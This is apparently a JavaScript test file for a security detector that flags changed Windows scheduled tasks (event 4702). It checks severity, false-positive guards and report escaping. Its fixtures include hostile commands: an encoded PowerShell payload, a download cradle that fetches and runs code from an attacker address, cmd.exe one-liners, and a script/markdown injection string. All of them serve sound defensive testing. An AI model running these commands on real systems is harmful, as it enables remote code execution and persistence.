// Scheduled tasks that were changed (event 4702): a built-in task rewritten to run an intruder's command,
// a task pointed at a new program, and the trigger changes and updater refreshes Windows logs all day.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { parseLog } from '../src/parsers.js';
import { parseWindowsDocument, parseWindowsXmlEvent } from '../src/windows.js';
import { createDetector } from '../src/engine.js';
import { toMarkdown, describeEvent } from '../src/report.js';
import { toCaseFile, parseCaseFile } from '../src/casefile.js';

const run = (events, opts) => {
  const det = createDetector(opts);
  const alerts = new Map();
  const actions = [];
  for (const e of [...events].sort((a, b) => a.ts - b.ts)) {
    const r = det.ingest(e);
    r.alerts.forEach((a) => alerts.set(a.id, a));
    actions.push(...r.actions);
  }
  return { det, actions, alerts: [...alerts.values()] };
};

const T0 = Date.parse('2026-12-14T03:00:00Z');
const props = (values) => values.map((Value) => ({ Value }));
const auth = (s, user, ip, ok) => ({ type: 'auth', ts: T0 + s * 1000, ip, user, ok, knownUser: true, source: 'windows' });
const made = (s, name, command, { actor = 'it-admin', host = 'APP01' } = {}) =>
  ({ type: 'admin', ts: T0 + s * 1000, kind: 'task-created', eventId: 4698, actor, host, task: name, command, runAs: 'SYSTEM' });
const changed = (s, name, command, { actor = 'it-admin', host = 'APP01', runAs = 'SYSTEM', hidden = false, com = false } = {}) =>
  ({ type: 'admin', ts: T0 + s * 1000, kind: 'task-changed', eventId: 4702, actor, host, task: name, command, runAs, hidden, com });
const gone = (s, name, { actor = 'it-admin', host = 'APP01' } = {}) => ({ type: 'admin', ts: T0 + s * 1000, kind: 'task-deleted', eventId: 4699, actor, host, task: name });
const breakIn = (user = 'svc-sql', ip = '203.0.113.140') => [...Array.from({ length: 6 }, (_, i) => auth(i, user, ip, false)), auth(10, user, ip, true)];
const of = (alerts, ...rules) => alerts.filter((a) => rules.includes(a.rule));

test('the sample taskchange.xml: a rewritten Microsoft task is tied to the break-in, the admin gets a medium, and routine 4702s stay quiet', () => {
  const events = parseLog(readFileSync(new URL('../samples/taskchange.xml', import.meta.url), 'utf8'));
  assert.equal(events.filter((e) => e.kind === 'task-changed').length, 4);
  const { det, alerts, actions } = run(events);
  assert.deepEqual(alerts.map((a) => [a.rule, a.severity, a.ip ?? null]), [
    ['task-created', 'medium', null],
    ['brute-force', 'high', '203.0.113.140'],
    ['compromise-suspected', 'critical', '203.0.113.140'],
    ['task-changed-command', 'critical', '203.0.113.140'],
    ['task-changed', 'medium', null],
  ]);
  const [, , , hijack, admin] = alerts;
  assert.deepEqual([hijack.mitre, hijack.tactic, hijack.user, hijack.task], ['T1053.005', 'Persistence', 'svc-sql', '\\Microsoft\\Windows\\Defrag\\ScheduledDefrag']);
  assert.equal(hijack.detail, '"svc-sql" changed the scheduled task "\\Microsoft\\Windows\\Defrag\\ScheduledDefrag" on APP01.corp.example, which now runs an encoded PowerShell command, 1m 20s after a suspected break-in on "svc-sql" from 203.0.113.140');
  assert.match(hijack.evidence, /^event 4702, runs as SYSTEM, hidden, command: C:\\Windows\\System32\\WindowsPowerShell\\v1\.0\\powershell\.exe -NoP -W Hidden -enc SQBF/);
  assert.equal(admin.detail, '"it-admin" changed the scheduled task "\\Inventory report" on APP01.corp.example, which now runs a different command');
  assert.equal(admin.evidence, 'event 4702, runs as CORP\\svc-inventory, command: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -File C:\\Scripts\\inventory-v2.ps1, was: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -File C:\\Scripts\\inventory.ps1');
  // A changed task has no address to block. The break-in already blocked the attacker.
  assert.deepEqual(actions.filter((a) => a.type === 'block').map((b) => b.ip), ['203.0.113.140']);
  for (const quiet of ['it-admin', 'alice', 'app01$']) assert.ok(!alerts.some((a) => a.ip && a.user === quiet), `${quiet} is never tied to an attacker`);
  const md = toMarkdown(det.snapshot());
  assert.match(md, /\| Scheduled tasks created \| 1 \|/);
  assert.match(md, /\| Scheduled tasks changed \| 4 \|/);
  assert.match(md, /```\n203\.0\.113\.140\n```/, 'the attacker is the only indicator');
});

test('4702 from XML and JSON: the new definition is read from TaskContentNew, and an empty name is dropped', () => {
  const content = '<?xml version="1.0" encoding="UTF-16"?><Task><Principals><Principal id="Author"><UserId>S-1-5-18</UserId></Principal></Principals><Settings><Hidden>true</Hidden></Settings><Actions Context="Author"><Exec><Command>cmd.exe</Command><Arguments>/c whoami &gt; C:\\Windows\\Temp\\o.txt</Arguments></Exec></Actions></Task>';
  const at = (ms) => `/Date(${T0 + ms})/`;
  const events = parseWindowsDocument(JSON.stringify([
    { TimeCreated: at(0), Id: 4702, MachineName: 'APP01', Properties: props(['S-1-5-21-1-2-3-1305', 'SVC-SQL', 'CORP', '0x5a1c2', '\\Microsoft\\Windows\\Defrag\\ScheduledDefrag', content]) },
    { TimeCreated: at(1), Id: 4702, MachineName: 'APP01', Properties: props(['S-1-5-21-1-2-3-1305', 'svc-sql', 'CORP', '0x5a1c2', '-', content]) },
  ]));
  assert.deepEqual(events, [{
    type: 'admin', ts: T0, eventId: 4702, actor: 'svc-sql', host: 'APP01', source: 'windows', kind: 'task-changed',
    task: '\\Microsoft\\Windows\\Defrag\\ScheduledDefrag', command: 'cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt', runAs: 'SYSTEM', hidden: true, com: false,
  }]);
  // In an XML export the definition is escaped twice. The old definition in a 4698 field name is not read as the new one.
  const xml = `<Event><System><EventID>4702</EventID><TimeCreated SystemTime='2026-12-14T03:00:00.0000000Z'/><Computer>APP01</Computer></System><EventData><Data Name='SubjectUserName'>svc-sql</Data><Data Name='TaskName'>\\x &amp; y</Data><Data Name='TaskContentNew'>${content.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')}</Data></EventData></Event>`;
  const e = parseWindowsXmlEvent(xml);
  assert.deepEqual([e.kind, e.task, e.command, e.runAs, e.hidden], ['task-changed', '\\x & y', 'cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt', 'SYSTEM', true]);
});

test('a task changed to run a command is critical whoever did it, and a known task pointed at a new program is medium', () => {
  // No break-in needed: an encoded command in a built-in task is never normal.
  const lone = run([changed(0, '\\Microsoft\\Windows\\Defrag\\ScheduledDefrag', 'powershell.exe -nop -enc SQBFAFgA', { actor: 'app01$' })]).alerts;
  assert.deepEqual(lone.map((a) => [a.rule, a.severity, a.ip ?? null]), [['task-changed-command', 'critical', null]]);
  assert.equal(lone[0].evidence, 'event 4702, runs as SYSTEM, command: powershell.exe -nop -enc SQBFAFgA');
  // A task Tripline saw being made with a normal program, then turned into a download cradle: critical, and the old command is shown.
  const turned = of(run([made(0, '\\Report', 'C:\\Scripts\\report.exe'), changed(60, '\\REPORT', 'powershell -w hidden -c "iex (iwr http://203.0.113.140/a)"')]).alerts, 'task-changed-command');
  assert.equal(turned.length, 1);
  assert.match(turned[0].evidence, /, was: C:\\Scripts\\report\.exe$/);
  // A guessed account changing any task gets at least a medium alert, with the attacker's address.
  const linked = of(run([...breakIn(), changed(30, '\\Vendor\\Sync', 'C:\\ProgramData\\Vendor\\sync.exe', { actor: 'svc-sql' })]).alerts, 'task-changed');
  assert.deepEqual(linked.map((a) => [a.severity, a.ip]), [['medium', '203.0.113.140']]);
  assert.match(linked[0].detail, /changed the scheduled task "\\Vendor\\Sync" on APP01, 20s after a suspected break-in on "svc-sql" from 203\.0\.113\.140$/);
  // Two changes to the same task in the hour update one alert.
  const twice = of(run([made(0, '\\x', 'C:\\a.exe'), changed(10, '\\x', 'C:\\b.exe'), changed(20, '\\x', 'C:\\c.exe')]).alerts, 'task-changed');
  assert.equal(twice.length, 1);
  assert.match(twice[0].evidence, /command: C:\\c\.exe, was: C:\\b\.exe$/);
});

test('false positive guards: trigger changes, updaters refreshing their own tasks, other computers and other accounts stay quiet', () => {
  const quiet = (events) => of(run(events).alerts, 'task-changed', 'task-changed-command');
  // Windows writes 4702 when only a trigger or a setting changes. The command is the same, so nothing new runs.
  assert.deepEqual(quiet([made(0, '\\Inventory', 'powershell.exe -NoProfile -File C:\\Scripts\\inv.ps1'), changed(60, '\\Inventory', 'powershell.exe -NoProfile -File C:\\Scripts\\inv.ps1')]), []);
  // The same goes for an atexec task already flagged when it was made: no second critical for a trigger change.
  assert.deepEqual(quiet([made(0, '\\q', 'cmd.exe /C whoami > %windir%\\Temp\\q.tmp 2>&1'), changed(1, '\\q', 'cmd.exe /C whoami > %windir%\\Temp\\q.tmp 2>&1')]), []);
  // An updater refreshing a task Tripline never saw being made, with a normal program.
  assert.deepEqual(quiet([changed(0, '\\GoogleSystem\\GoogleUpdater\\GoogleUpdaterTaskSystem', 'C:\\Program Files (x86)\\Google\\GoogleUpdater\\134.0.6998.0\\updater.exe --wake', { actor: 'app01$' })]), []);
  assert.deepEqual(quiet([changed(0, '\\OneDrive Standalone Update Task', 'C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe', { actor: 'alice' })]), []);
  // An admin's PowerShell script with -ExecutionPolicy Bypass is a normal task, not a command line.
  assert.deepEqual(quiet([changed(0, '\\Backup', 'powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1')]), []);
  // A task with the same name on another computer is a different task.
  assert.deepEqual(quiet([made(0, '\\x', 'C:\\a.exe', { host: 'APP01' }), changed(5, '\\x', 'C:\\b.exe', { host: 'APP02' })]), []);
  // A break-in on another account, or more than an hour earlier, does not make an admin's change an attack.
  assert.deepEqual(quiet([...breakIn(), changed(30, '\\Vendor\\Sync', 'C:\\ProgramData\\Vendor\\sync.exe', { actor: 'it-admin' })]), []);
  assert.deepEqual(quiet([...breakIn(), changed(3700, '\\Vendor\\Sync', 'C:\\ProgramData\\Vendor\\sync.exe', { actor: 'svc-sql' })]), []);
  // A change never blocks or locks anything on its own.
  assert.deepEqual(run([changed(0, '\\x', 'cmd.exe /c a & b')]).actions, []);
});

test('a change keeps the task\'s age: a 4699 still measures life from the 4698, and a task only seen changed is never "short lived"', () => {
  const short = (events) => of(run(events).alerts, 'task-short-lived');
  // atexec style: made, changed, deleted within a minute. The deletion repeats the newest command.
  const r = short([made(0, '\\z', 'C:\\a.exe'), changed(5, '\\z', 'cmd.exe /c whoami > C:\\Windows\\Temp\\z.tmp'), gone(10, '\\z')]);
  assert.equal(r.length, 1);
  assert.match(r[0].detail, /10s after it was created, and it ran a command shell one-liner$/);
  // A task first seen in a 4702 was made before the log starts, so deleting it a moment later is not proof of anything.
  assert.deepEqual(short([changed(0, '\\Old', 'C:\\a.exe'), gone(5, '\\Old')]), []);
  assert.equal(run([changed(0, '\\Old', 'C:\\a.exe'), gone(5, '\\Old')]).det.snapshot().stats.tasksChanged, 1);
});

test('hostile task names and commands in a 4702 stay inert in the report, feed and case file', () => {
  const hostile = 'evil`|](http://x.example)\n## Fake <script>alert(1)</script>';
  const events = [...breakIn(hostile), changed(20, hostile + 'x'.repeat(400), `cmd.exe /c ${hostile} > C:\\o`, { actor: hostile, host: hostile, runAs: hostile })];
  const { det, alerts } = run(events);
  const md = toMarkdown(det.snapshot());
  assert.ok(!md.includes('\n## Fake'), 'a newline cannot start a new section');
  assert.ok(!md.includes('`|]'), 'a backtick or pipe cannot leave its code span');
  for (const line of md.split('\n')) {
    for (let i = line.indexOf('<script>'); i >= 0; i = line.indexOf('<script>', i + 1)) {
      assert.equal((line.slice(0, i).match(/`/g) || []).length % 2, 1, `outside a code span: ${line}`);
    }
  }
  assert.ok(of(alerts, 'task-changed-command').length === 1, 'the hostile command was still flagged');
  assert.ok(alerts.every((a) => a.detail.length <= 400 && a.evidence.length <= 400), 'nothing is cut short when saved to a case file');
  const c = parseCaseFile(toCaseFile({ alerts }, { stats: det.snapshot().stats }));
  assert.equal(c.skipped, 0);
  assert.equal(c.meta.stats.tasksChanged, 1);
  assert.equal(describeEvent(changed(0, '\\Microsoft\\Windows\\Defrag\\ScheduledDefrag', 'cmd.exe /c x')).text, 'Windows task \\Microsoft\\Windows\\Defrag\\ScheduledDefrag changed by it-admin on APP01: cmd.exe /c x');
  assert.ok(!describeEvent({ type: 'admin', kind: 'task-changed' }).text.includes('undefined'));
});
